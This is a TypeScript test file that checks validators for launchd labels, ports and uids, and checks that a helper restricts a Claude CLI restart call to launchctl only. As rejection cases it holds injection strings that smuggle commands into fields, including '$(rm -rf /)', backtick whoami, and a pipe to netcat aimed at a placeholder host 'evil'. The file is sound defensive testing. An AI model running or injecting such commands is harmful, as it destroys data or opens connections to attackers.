import { test, expect, describe } from "bun:test";
import {
  validateLaunchLabel,
  validatePort,
  buildClaudeRestartInvocation,
} from "../memory-control";

describe("validateLaunchLabel — BUG-A5-4 shell injection guard", () => {
  test("accepts a normal reverse-DNS label", () => {
    expect(validateLaunchLabel("com.openclaw.dashboard")).toBe(
      "com.openclaw.dashboard",
    );
  });

  test("accepts dashes and underscores", () => {
    expect(validateLaunchLabel("com.example.app-v2_beta")).toBe(
      "com.example.app-v2_beta",
    );
  });

  test("rejects shell metacharacters: semicolon", () => {
    expect(() => validateLaunchLabel("x; touch /tmp/pwned #")).toThrow();
  });

  test("rejects backtick injection", () => {
    expect(() => validateLaunchLabel("x`whoami`")).toThrow();
  });

  test("rejects $() command substitution", () => {
    expect(() => validateLaunchLabel("$(rm -rf /)")).toThrow();
  });

  test("rejects pipe", () => {
    expect(() => validateLaunchLabel("x|nc evil 4242")).toThrow();
  });

  test("rejects whitespace", () => {
    expect(() => validateLaunchLabel("x y")).toThrow();
  });

  test("rejects path traversal slash", () => {
    expect(() => validateLaunchLabel("../../../usr/bin/evil")).toThrow();
  });

  test("rejects empty string", () => {
    expect(() => validateLaunchLabel("")).toThrow();
  });

  test("rejects label longer than 128 chars", () => {
    expect(() => validateLaunchLabel("a".repeat(129))).toThrow();
  });
});

describe("validatePort", () => {
  test("accepts valid port", () => {
    expect(validatePort(3000)).toBe(3000);
  });
  test("rejects 0", () => {
    expect(() => validatePort(0)).toThrow();
  });
  test("rejects negative", () => {
    expect(() => validatePort(-1)).toThrow();
  });
  test("rejects > 65535", () => {
    expect(() => validatePort(70000)).toThrow();
  });
  test("rejects float", () => {
    expect(() => validatePort(3000.5)).toThrow();
  });
  test("rejects NaN", () => {
    expect(() => validatePort(NaN)).toThrow();
  });
});

describe("buildClaudeRestartInvocation — BUG-D-87 scope claude permissions to launchctl", () => {
  test("uses --permission-mode default (NOT bypassPermissions)", () => {
    const { args } = buildClaudeRestartInvocation(
      3000,
      "com.openclaw.dashboard",
      501,
    );
    const idx = args.indexOf("--permission-mode");
    expect(idx).toBeGreaterThanOrEqual(0);
    expect(args[idx + 1]).toBe("default");
    expect(args).not.toContain("bypassPermissions");
  });

  test("passes --allowed-tools exactly 'Bash(launchctl:*)'", () => {
    const { args } = buildClaudeRestartInvocation(
      3000,
      "com.openclaw.dashboard",
      501,
    );
    const idx = args.indexOf("--allowed-tools");
    expect(idx).toBeGreaterThanOrEqual(0);
    expect(args[idx + 1]).toBe("Bash(launchctl:*)");
  });

  test("invokes Claude in --print (non-interactive) mode", () => {
    const { args } = buildClaudeRestartInvocation(
      3000,
      "com.openclaw.dashboard",
      501,
    );
    expect(args).toContain("--print");
  });

  test("prompt is restricted to launchctl operations (no curl / no other commands)", () => {
    const { prompt } = buildClaudeRestartInvocation(
      3000,
      "com.openclaw.dashboard",
      501,
    );
    expect(prompt).toContain("launchctl kickstart -k gui/501/com.openclaw.dashboard");
    expect(prompt.toLowerCase()).not.toContain("curl");
    expect(prompt.toLowerCase()).not.toContain("read ");
    expect(prompt.toLowerCase()).not.toContain("edit ");
    expect(prompt.toLowerCase()).not.toContain("write ");
  });

  test("rejects an unsafe launchd label before constructing the prompt", () => {
    expect(() =>
      buildClaudeRestartInvocation(3000, "x; rm -rf /", 501),
    ).toThrow();
  });

  test("rejects an invalid port", () => {
    expect(() =>
      buildClaudeRestartInvocation(0, "com.openclaw.dashboard", 501),
    ).toThrow();
  });

  test("rejects a non-numeric uid (defense in depth)", () => {
    expect(() =>
      buildClaudeRestartInvocation(
        3000,
        "com.openclaw.dashboard",
        "$(whoami)",
      ),
    ).toThrow();
  });
});
